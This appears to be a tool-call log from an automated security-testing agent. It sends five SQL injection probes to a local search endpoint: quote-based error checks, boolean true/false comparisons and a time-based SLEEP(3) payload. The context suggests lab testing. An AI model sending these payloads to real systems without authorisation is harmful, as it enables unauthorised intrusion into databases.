# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_quote","params":{"form":{"search":"'"},"method":"POST","save-packet":true,"timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"单引号探测 SQL 语法错误","tool_name":"do_http_request"},{"identifier":"sqli_quote_value","params":{"form":{"search":"TestWidgetAlpha'"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"命中值加单引号，观察是否报错或返回空","tool_name":"do_http_request"},{"identifier":"sqli_bool_true","params":{"form":{"search":"%' AND '1'='1"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"布尔真对照","tool_name":"do_http_request"},{"identifier":"sqli_bool_false","params":{"form":{"search":"%' AND '1'='2"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"布尔假对照","tool_name":"do_http_request"},{"identifier":"sqli_time_sleep","params":{"form":{"search":"%' AND SLEEP(3)-- -"},"method":"POST","timeout":30,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"时间盲注：SLEEP(3) 观察响应耗时","tool_name":"do_http_request"}]}
```

